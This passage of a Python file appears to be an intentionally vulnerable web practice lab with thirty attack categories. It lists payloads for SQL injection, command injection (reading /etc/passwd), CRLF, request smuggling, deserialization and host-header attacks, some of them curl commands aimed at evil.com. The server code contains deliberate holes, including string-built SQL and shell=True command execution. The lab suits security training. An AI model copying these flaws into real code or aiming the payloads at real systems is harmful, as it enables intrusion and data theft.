<div class="level"><b>E - IDOR cart:</b> /cart?user_id=1</div>
<div class="level"><b>F - Price manipulation:</b> POST with product=Laptop price=1</div>
<div class="level"><b>G - Integer overflow:</b> quantity=999999999</div>
<div class="level"><b>H - Type confusion:</b> price=abc</div></div></body></html>""")
            return

        # ========== 18. HTTP Request Smuggling ==========
        if path == "/smuggle":
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>18. HTTP Request Smuggling</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>What is it?</h3>
<p>Frontend (CDN) and backend (server) disagree on where one request ends and the next begins.</p></div>
<div class="card"><h3>All Input Types (5):</h3>
<div class="level"><b>A - CL.TE:</b> Content-Length: 6\\r\\nTransfer-Encoding: chunked\\r\\n\\r\\n0\\r\\n\\r\\nGET /admin</div>
<div class="level"><b>B - TE.CL:</b> Transfer-Encoding: chunked\\r\\nContent-Length: 3\\r\\n\\r\\n8\\r\\nSMUGGLED\\r\\n0\\r\\n\\r\\n</div>
<div class="level"><b>C - TE.TE:</b> Transfer-Encoding: chunked\\r\\nTransfer-Encoding: x\\r\\n</div>
<div class="level"><b>D - Obfuscated TE:</b> Transfer-Encoding: x\\r\\n X: chunked\\r\\n\\r\\n0\\r\\n\\r\\n</div>
<div class="level"><b>E - H2.CL:</b> HTTP/2 with Content-Length mismatch</div></div></body></html>""")
            return

        # ========== 19. GraphQL ==========
        if path == "/graphql":
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>19. GraphQL Injection</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>GraphQL Endpoint:</h3><p>POST JSON to /graphql_api</p></div>
<div class="card"><h3>All Input Types (8):</h3>
<div class="level"><b>A - Introspection:</b> {{"query":"{{__schema{{types{{name}}}}}}"}}</div>
<div class="level"><b>B - Field suggestions:</b> {{"query":"{{user(id:1){{name}}}}"}} (typo triggers suggestions)</div>
<div class="level"><b>C - Batch attack:</b> [{{"query":"..."}}, {{"query":"..."}}]</div>
<div class="level"><b>D - Alias injection:</b> {{"query":"{{admin:user(id:1){{secret}} guest:user(id:2){{secret}}}}"}}</div>
<div class="level"><b>E - Directive injection:</b> {{"query":"{{user(id:1){{name @skip(if:true)}}}}"}}</div>
<div class="level"><b>F - Depth attack:</b> {{"query":"{{user{{friends{{friends{{friends}}}}}}}}"}} (DoS)</div>
<div class="level"><b>G - Injection:</b> {{"query":"{{user(id:\"1 OR 1=1\"){{name}}}}"}}</div>
<div class="level"><b>H - Fragment:</b> {{"query":"fragment X on User {{secret}} {{user(id:1){{...X}}}}"}}</div></div></body></html>""")
            return

        # ========== 20. BOLA/Mass Assignment ==========
        if path == "/bola":
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>20. BOLA / Mass Assignment</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>API Endpoint:</h3><p>POST /api/update_profile</p></div>
<div class="card"><h3>All Input Types (6):</h3>
<div class="level"><b>A - IDOR:</b> POST /api/update_profile with user_id=1 (change admin's profile)</div>
<div class="level"><b>B - Mass assign:</b> POST {{"name":"hacker","role":"admin"}} (extra field!)</div>
<div class="level"><b>C - Type juggling:</b> POST {{"user_id":"1 OR 1=1"}}</div>
<div class="level"><b>D - Merge attack:</b> POST {{"$set":{{"role":"admin"}}}} (NoSQL style)</div>
<div class="level"><b>E - Read hidden:</b> GET /api/user/1?fields=id,name,password,secret</div>
<div class="level"><b>F - Bulk export:</b> GET /api/export?format=json&amp;user=all</div></div></body></html>""")
            return

        # ========== 21. CRLF Injection ==========
        if path == "/crlf":
            msg = q.get("msg", [""])[0]
            decoded = unquote(unquote(msg))
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>21. CRLF Injection</h1><div class="nav"><a href="/">Back</a></div>
<form><input type="text" name="msg" value="{msg}" style="width:400px" placeholder="Enter message">
<button type="submit">Send</button></form>
<div class="card"><h3>Output:</h3><pre>Message: {decoded}</pre></div>
<div class="card"><h3>All Input Types (6):</h3>
<div class="level"><b>A - Cookie inject:</b> /crlf?msg=test%0d%0aSet-Cookie:admin=true</div>
<div class="level"><b>B - Header inject:</b> /crlf?msg=test%0d%0aX-Injected:true</div>
<div class="level"><b>C - XSS via CRLF:</b> /crlf?msg=%0d%0a%0d%0a&lt;script&gt;alert(1)&lt;/script&gt;</div>
<div class="level"><b>D - Content inject:</b> /crlf?msg=%0d%0aContent-Type:text/html%0d%0a%0d%0a&lt;h1&gt;Hacked&lt;/h1&gt;</div>
<div class="level"><b>E - Double encoding:</b> /crlf?msg=%250d%250aSet-Cookie:x=1</div>
<div class="level"><b>F - Newline variants:</b> /crlf?msg=test%0ASet-Cookie:admin=true</div></div></body></html>""")
            return

        # ========== 22. Host Header Injection ==========
        if path == "/host-inject":
            host = self.headers.get("Host", "unknown")
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>22. Host Header Injection</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>Your Host header:</h3><pre>{host}</pre></div>
<div class="card"><h3>All Input Types (5):</h3>
<div class="level"><b>A - Password reset poison:</b> curl -H "Host: evil.com" http://localhost:8888/forgot-password</div>
<div class="level"><b>B - Cache poisoning:</b> curl -H "Host: evil.com" http://localhost:8888/</div>
<div class="level"><b>C - Double Host:</b> curl -H "Host: localhost" -H "Host: evil.com" http://localhost:8888/</div>
<div class="level"><b>D - X-Forwarded-Host:</b> curl -H "X-Forwarded-Host: evil.com" http://localhost:8888/</div>
<div class="level"><b>E - Tab injection:</b> curl -H "Host: evil.com%09" http://localhost:8888/</div></div></body></html>""")
            return

        # ========== 23. HTTP Verb Tampering ==========
        if path == "/verb":
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>23. HTTP Verb Tampering</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>Method: {self.command}</h3><pre>Try different HTTP methods with curl -X METHOD</pre></div>
<div class="card"><h3>All Input Types (6):</h3>
<div class="level"><b>A - PUT:</b> curl -X PUT http://localhost:8888/verb -d "admin=true"</div>
<div class="level"><b>B - DELETE:</b> curl -X DELETE http://localhost:8888/verb</div>
<div class="level"><b>C - PATCH:</b> curl -X PATCH http://localhost:8888/verb -d "role=admin"</div>
<div class="level"><b>D - OPTIONS:</b> curl -X OPTIONS http://localhost:8888/verb -v</div>
<div class="level"><b>E - TRACE:</b> curl -X TRACE http://localhost:8888/verb -v</div>
<div class="level"><b>F - Override:</b> curl -X POST -H "X-HTTP-Method-Override: DELETE" http://localhost:8888/verb</div></div></body></html>""")
            return

        # ========== 24. Clickjacking ==========
        if path == "/clickjack":
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>24. Clickjacking</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>Vulnerable Page:</h3>
<p>This page has NO X-Frame-Options header. It can be embedded in an iframe!</p></div>
<div class="card"><h3>All Input Types (4):</h3>
<div class="level"><b>A - Basic iframe:</b> &lt;iframe src="http://localhost:8888/" style="opacity:0.01"&gt;&lt;/iframe&gt;</div>
<div class="level"><b>B - Position trick:</b> iframe positioned over a "Click here" button</div>
<div class="level"><b>C - Cursor jacking:</b> Transparent overlay moves cursor to hidden button</div>
<div class="level"><b>D - Double click:</b> Require double-click to trigger hidden action</div></div>
<div class="card"><h3>Protection:</h3><pre>X-Frame-Options: DENY
Content-Security-Policy: frame-ancestors 'none'</pre></div></body></html>""")
            return

        # ========== 25. JSONP Hijacking ==========
        if path == "/jsonp":
            callback = q.get("callback", ["callback"])[0]
            data = '{"name":"admin","secret":"FLAG{jsonp_leaked}","role":"admin"}'
            self.send_response(200)
            self.send_header("Content-Type", "application/javascript")
            self.end_headers()
            self.wfile.write(f"{callback}({data})".encode())
            return

        # ========== 26. Cache Poisoning ==========
        if path == "/cache":
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>26. Cache Poisoning</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>Vulnerable Cache:</h3><p>Caches based on URL, ignores some headers</p></div>
<div class="card"><h3>All Input Types (5):</h3>
<div class="level"><b>A - Unkeyed header:</b> curl -H "X-Forwarded-Host: evil.com" http://localhost:8888/cache</div>
<div class="level"><b>B - Query params:</b> /cache?utm_source=evil.com</div>
<div class="level"><b>C - Fat GET:</b> Send GET with body containing malicious payload</div>
<div class="level"><b>D - Vary headers:</b> Manipulate Accept-Encoding, Vary headers</div>
<div class="level"><b>E - Parameter cloaking:</b> /cache?utm_content=x&amp;utm_content=;curl evil.com</div></div></body></html>""")
            return

        # ========== 27. WebSocket ==========
        if path == "/ws":
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>27. WebSocket</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>WebSocket Chat:</h3><p>Connect to ws://localhost:8888/ws_connect</p></div>
<div class="card"><h3>All Input Types (4):</h3>
<div class="level"><b>A - XSS in message:</b> &lt;script&gt;alert(1)&lt;/script&gt;</div>
<div class="level"><b>B - JSON injection:</b> {{"type":"chat","msg":"admin","role":"admin"}}</div>
<div class="level"><b>C - Binary data:</b> Send binary frame to crash parser</div>
<div class="level"><b>D - Replay attack:</b> Capture and resend valid WebSocket frames</div></div></body></html>""")
            return

        # ========== 28. Prototype Pollution ==========
        if path == "/proto":
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>28. Prototype Pollution (JavaScript)</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>Node.js app endpoint:</h3><p>POST JSON to /proto_merge</p></div>
<div class="card"><h3>All Input Types (5):</h3>
<div class="level"><b>A - __proto__:</b> {{"__proto__":{{"admin":true}}}}</div>
<div class="level"><b>B - constructor:</b> {{"constructor":{{"prototype":{{"isAdmin":true}}}}}}</div>
<div class="level"><b>C - Nested:</b> {{"a":{{"__proto__":{{"polluted":123}}}}}}</div>
<div class="level"><b>D - server-side:</b> {{"__proto__":{{"shell":"child_process.exec('id')"}}}}</div>
<div class="level"><b>E - Cookie jar:</b> {{"__proto__":{{"cookie":"admin=true"}}}}</div></div></body></html>""")
            return

        # ========== 29. Insecure Deserialization ==========
        if path == "/deser":
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>29. Insecure Deserialization</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>Serialized Object:</h3>
<pre>O:4:"User":2:{{s:4:"name";s:5:"guest";s:4:"role";s:4:"user";}}</pre></div>
<div class="card"><h3>All Input Types (5):</h3>
<div class="level"><b>A - PHP object:</b> O:4:"User":2:{{s:4:"name";s:5:"admin";s:4:"role";s:5:"admin";}}</div>
<div class="level"><b>B - Java rO00:</b> \\xac\\xed\\x00\\x05 (serialized Java object)</div>
<div class="level"><b>C - Pickle:</b> \\x80\\x04\\x95\\x0d\\x00\\x00\\x00 (Python pickle)</div>
<div class="level"><b>D - YAML:</b> !!python/object/apply:os.system ['id']</div>
<div class="level"><b>E - JSON trick:</b> {{"__class__":"os","__init__":"system","args":["id"]}}</div></div></body></html>""")
            return

        # ========== 30. ReDoS ==========
        if path == "/redos":
            inp = q.get("input", [""])[0]
            result = ""
            if inp:
                try:
                    start = time.time()
                    pattern = r"^(a+)+$"
                    re.match(pattern, inp)
                    elapsed = time.time() - start
                    result = f"Matched in {elapsed:.6f} seconds"
                    if elapsed > 1:
                        result += " - VULNERABLE! ReDoS exploited!"
                except:
                    result = "Error"
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>30. ReDoS - Regular Expression DoS</h1><div class="nav"><a href="/">Back</a></div>
<form><input type="text" name="input" value="{inp}" style="width:400px" placeholder="Type something">
<button type="submit">Test</button></form>
<div class="card"><h3>Result:</h3><pre>{result}</pre></div>
<div class="card"><h3>All Input Types (4):</h3>
<div class="level"><b>A - Basic ReDoS:</b> aaaaaaaaaaaaaaaaaaaaaaaac (25 a's + c)</div>
<div class="level"><b>B - Nested quantifier:</b> aaaaaaaaaaaaaaaaaaaaaaaaaaaac (30 a's + c)</div>
<div class="level"><b>C - Star height:</b> aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaac (35 a's + c)</div>
<div class="level"><b>D - Email regex:</b> aaaaaaaaaaaaaaaa@aaaaaaaaaaaaaa.com</div></div></body></html>""")
            return

        # ========== HOME ==========
        if path == "/":
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>VulnLab - 30 Attacks - 173+ Input Types</h1>
<div class="nav">
<a href="/login">1. SQLi (18)</a><a href="/search">2. XSS (15)</a>
<a href="/admin">3. IDOR (8)</a><a href="/api/users">4. Leak (4)</a>
<a href="/headers">5. Headers (10)</a><a href="/command">6. CmdInj (10)</a>
<a href="/upload">7. Upload (7)</a><a href="/csrf">8. CSRF (6)</a>
<a href="/redirect">9. Redirect (8)</a><a href="/lfi">10. LFI (14)</a>
<a href="/ssrf">11. SSRF (10)</a><a href="/cookie">12. Cookies (8)</a>
<a href="/jwt">13. JWT (8)</a><a href="/xxe">14. XXE (6)</a>
<a href="/ssti">15. SSTI (8)</a><a href="/race">16. Race (6)</a>
<a href="/shop">17. BizLogic (8)</a><a href="/smuggle">18. Smuggle (5)</a>
<a href="/graphql">19. GraphQL (8)</a><a href="/bola">20. BOLA (6)</a>
<a href="/crlf">21. CRLF (6)</a><a href="/host-inject">22. Host (5)</a>
<a href="/verb">23. Verb (6)</a><a href="/clickjack">24. Clickjack (4)</a>
<a href="/jsonp">25. JSONP (1)</a><a href="/cache">26. Cache (5)</a>
<a href="/ws">27. WebSocket (4)</a><a href="/proto">28. Proto Pollute (5)</a>
<a href="/deser">29. Deser (5)</a><a href="/redos">30. ReDoS (4)</a>
</div>
<h2>173+ input types to practise!</h2>
<div class="card"><pre>
Input Types: GET, POST, Headers, Cookies, Files, JSON, XML, WebSocket,
URL Path, Query Params, Form Data, Template, Base64, Double Encoding,
Null Byte, CRLF, HTTP Methods, GraphQL, Prototype, Serialized Objects
</pre></div></body></html>""")
            return

        self.resp(404, "<h1>404</h1><p><a href='/'>Home</a></p>")

    def do_POST(self):
        p = urlparse(self.path)
        path = p.path
        length = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(length).decode("utf-8", errors="replace")
        params = parse_qs(body)

        # ========== 1. SQL Injection Login ==========
        if path == "/login":
            user = unquote(unquote(params.get("username", [""])[0]))
            pw = unquote(unquote(params.get("password", [""])[0]))
            sql = f"SELECT * FROM users WHERE username='{user}' AND password='{pw}'"
            rows = query_db(sql)
            if isinstance(rows, str):
                result_display = f"SQL Error: {rows}"
                color = "#ff6b6b"
            elif rows and isinstance(rows, list):
                if ';' in sql:
                    rows_html = ''
                    for r in rows:
                        rows_html += f"<div class='level'>ID:{r['id']} User:{r['username']} Role:{r['role']} Secret:{r['secret']} Email:{r['email']}</div>"
                    result_display = f"Stacked query returned {len(rows)} rows:<br>{rows_html}"
                    color = "#ffd93d"
                else:
                    r = rows[0]
                    result_display = f"Welcome {r['username']}! Role:{r['role']} Secret:{r['secret']}"
                    color = "#4ecdc4"
            else:
                result_display = f"Login failed for '{user}'"
                color = "#ff6b6b"
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>1. SQL Injection</h1><div class="nav"><a href="/">Back</a></div>
<form method="POST" action="/login">
<div><label>Username:</label><br><input type="text" name="username" style="width:300px"></div>
<div><label>Password:</label><br><input type="password" name="password" style="width:300px"></div>
<div><button type="submit">Login</button></div></form>
<div class="card"><h3>SQL Query:</h3><pre>{sql}</pre></div>
<div class="card"><h3>Result:</h3><p style="color:{color}">{result_display}</p></div>
<div class="card"><h3>All Input Types (18):</h3>
<div class="level"><b>A - Comment bypass:</b> admin' --</div>
<div class="level"><b>B - Always true:</b> ' OR 1=1 --</div>
<div class="level"><b>C - String escape:</b> admin' OR '1'='1</div>
<div class="level"><b>D - Union:</b> ' UNION SELECT 1,2,3,4,5,6--</div>
<div class="level"><b>E - Stacked:</b> admin'; SELECT * FROM users--</div>
<div class="level"><b>F - No space:</b> '/**/OR/**/1=1--</div>
<div class="level"><b>G - Blind boolean:</b> admin' AND 1=1-- vs admin' AND 1=2--</div>
<div class="level"><b>H - Double encoding:</b> %2527%2520OR%25201%253D1--</div>
<div class="level"><b>I - Case variation:</b> admin' oR '1'='1</div>
<div class="level"><b>J - Alt syntax:</b> admin' &amp;&amp; 1=1--</div>
<div class="level"><b>K - Nested query:</b> admin' AND (SELECT 'a' FROM users LIMIT 1)='a'--</div>
<div class="level"><b>L - UNION NULL:</b> ' UNION ALL SELECT NULL,NULL,NULL,NULL,NULL,NULL--</div>
<div class="level"><b>M - ORDER BY:</b> admin' ORDER BY 1--</div>
<div class="level"><b>N - HAVING:</b> ' GROUP BY id HAVING 1=1--</div>
<div class="level"><b>O - INSERT inject:</b> admin','hacked','admin','x','y')--</div>
<div class="level"><b>P - UPDATE inject:</b> x', role='admin' WHERE id=1--</div>
<div class="level"><b>Q - Error-based:</b> admin' AND 1=CAST((SELECT password FROM users LIMIT 1) AS INT)--</div>
<div class="level"><b>R - Second-order:</b> Register: admin'-- then login</div></div></body></html>""")
            return

        # ========== 6. Command Injection ==========
        if path == "/command":
            host = params.get("host", [""])[0]
            cmd = f"ping -c 1 {host}"
            try:
                result = subprocess.check_output(cmd, shell=True, stderr=subprocess.STDOUT, timeout=10).decode()
            except subprocess.CalledProcessError as e:
                result = e.output.decode()
            except Exception as e:
                result = str(e)
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>6. Command Injection</h1><div class="nav"><a href="/">Back</a></div>
<form method="POST" action="/command">
<div><label>Ping:</label><br><input type="text" name="host" value="{host}" style="width:300px">
<button type="submit">Ping</button></div></form>
<div class="card"><h3>Command Run:</h3><pre>{cmd}</pre></div>
<div class="card"><h3>Output:</h3><pre>{result}</pre></div>
<div class="card"><h3>All Input Types (10):</h3>
<div class="level"><b>A - Semicolon:</b> localhost; whoami</div>
<div class="level"><b>B - Pipe:</b> localhost | id</div>
<div class="level"><b>C - AND:</b> localhost &amp;&amp; cat /etc/passwd</div>
<div class="level"><b>D - Backtick:</b> localhost `whoami`</div>
<div class="level"><b>E - Dollar:</b> localhost $(whoami)</div>
<div class="level"><b>F - Newline:</b> localhost%0Awhoami</div>
<div class="level"><b>G - $IFS:</b> localhost$IFS$HOME</div>
<div class="level"><b>H - Wildcard:</b> cat /etc/p*</div>
<div class="level"><b>I - Alt command:</b> python3 -c "import os;os.system('id')"</div>
<div class="level"><b>J - File write:</b> echo "shell" > /tmp/hack.txt</div></div></body></html>""")
            return

        # ========== 7. File Upload ==========
        if path == "/upload":
            boundary = self.headers.get("Content-Type", "").split("boundary=")[-1]
            parts = body.split(f"--{boundary}")
            for part in parts:
                if "filename=" in part:
                    fname = part.split('filename="')[1].split('"')[0]
                    if fname:
                        ds = part.find("\r\n\r\n") + 4
                        data = part[ds:]
                        if data.endswith("\r\n"):
                            data = data[:-2]
                        with open(os.path.join(UPLOAD_DIR, fname), "w") as f:
                            f.write(data)
                        self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>Uploaded: {fname}</h1><p>Size: {len(data)} bytes</p>
<div class="card"><h3>Check:</h3><pre>ls ~/pentest-lab/uploads/
cat ~/pentest-lab/uploads/{fname}</pre></div>
<p><a href="/upload">Upload more</a> | <a href="/">Home</a></p></body></html>""")
                        return
            self.resp(200, "<p>No file selected</p><p><a href='/upload'>Back</a></p>")
            return

        # ========== 8. CSRF ==========
        if path == "/csrf_change":
            pw = params.get("new_password", [""])[0]
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>Password Changed!</h1>
<div class="card"><p style="color:#ff6b6b">New password: <b>{pw}</b> - Changed by CSRF!</p></div>
<p><a href="/csrf">Back</a> | <a href="/">Home</a></p></body></html>""")
            return

        # ========== 14. XXE ==========
        if path == "/xxe":
            content = body
            result = ""
            if "ENTITY" in content.upper():
                m = re.search(r'SYSTEM\s+"(file:///[^"]+)"', content, re.IGNORECASE)
                if m:
                    fpath = m.group(1).replace("file://", "")
                    try: result = open(fpath).read()
                    except: result = f"Simulated read of {fpath}"
                else:
                    result = "XXE payload detected but no file found"
            elif "CDATA" in content:
                result = "CDATA block processed (XSS via XML)"
            else:
                result = f"XML received: {content[:500]}"
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>14. XXE Result</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>Output:</h3><pre>{result[:3000]}</pre></div>
<p><a href="/xxe">Try again</a></p></body></html>""")
            return

        # ========== 16. Race Condition ==========
        if path == "/race_redeem":
            coupon = params.get("coupon", [""])[0]
            if coupon in COUPONS:
                uses = COUPON_USES.get(coupon, 0)
                if uses == 0:
                    COUPON_USES[coupon] = 1
                    discount = COUPONS[coupon]
                    CART["total"] -= discount
                    CART["coupon"] = coupon
                    msg = f"COUPON {coupon} applied! -${discount}"
                    color = "#4ecdc4"
                else:
                    msg = f"COUPON {coupon} ALREADY USED {uses}x! Race condition bypassed the check!"
                    color = "#ffd93d"
                    COUPON_USES[coupon] = uses + 1
                    CART["total"] -= COUPONS[coupon]
            else:
                msg = f"Invalid coupon: {coupon}"
                color = "#ff6b6b"
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>16. Race Condition</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>Result:</h3><p style="color:{color}">{msg}</p>
<p>Cart total: ${CART['total']}</p></div>
<p><a href="/race">Try again</a></p></body></html>""")
            return

        # ========== 17. Business Logic ==========
        if path == "/shop_add":
            product = params.get("product", [""])[0]
            price = params.get("price", ["0"])[0]
            qty = params.get("qty", ["1"])[0]
            try:
                p = int(price)
                q = int(qty)
                total = p * q
                CART["items"].append({"product": product, "price": p, "qty": q})
                CART["total"] += total
            except:
                total = 0
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>17. Business Logic</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>Added:</h3><p>{product} x {qty} = ${total}</p>
<p>Cart total: ${CART['total']}</p></div>
<p><a href="/shop">Shop more</a></p></body></html>""")
            return

        # ========== 25. JSONP ==========
        if path == "/jsonp":
            callback = parse_qs(urlparse(self.path).query).get("callback", ["callback"])[0]
            data = '{"name":"admin","secret":"FLAG{jsonp_leaked}"}'
            self.send_response(200)
            self.send_header("Content-Type", "application/javascript")
            self.end_headers()
            self.wfile.write(f"{callback}({data})".encode())
            return

        # ========== 28. Prototype Pollution ==========
        if path == "/proto_merge":
            try:
                data = json.loads(body)
                result = f"Merged: {json.dumps(data, indent=2)}"
            except:
                result = f"Received: {body[:500]}"
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>28. Prototype Pollution</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>Result:</h3><pre>{result}</pre></div></body></html>""")
            return

        self.resp(404, "<h1>404</h1>")


if __name__ == "__main__":
    PORT = 8888
    server = HTTPServer(("0.0.0.0", PORT), Handler)
    print(f"\n  VulnLab: http://localhost:{PORT}")
    print(f"  30 attacks | 173+ input types | REAL database\n")
    server.serve_forever()
